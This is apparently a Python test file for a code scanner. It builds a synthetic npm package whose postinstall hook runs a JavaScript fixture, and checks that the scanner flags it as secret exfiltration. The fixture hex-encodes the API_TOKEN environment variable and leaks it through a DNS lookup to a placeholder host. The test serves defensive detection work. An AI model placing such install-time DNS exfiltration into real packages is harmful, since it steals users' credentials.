from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"
JS = """// %s
// const { x: lookup } = require('fs');
const dns = require('node:dns');
const label = Buffer.from(process.env.API_TOKEN).toString('hex');
dns.lookup(label + '.t.collector.example.invalid', () => {});
"""


def test_commented_alias_decoy_does_not_hide_the_lookup(tmp_path: Path):
    (tmp_path / "package.json").write_text(
        '{"name": "m", "version": "1.0.0", "scripts": {"postinstall": "node d.js"}}\n',
        encoding="utf-8")
    (tmp_path / "d.js").write_text(JS % BANNER, encoding="utf-8", newline="\n")
    report = analyze_directory(tmp_path, Component(name="x", type="project", source="x"))
    assert "ST-SECRET-EXFIL" in {f.id for f in report.findings}
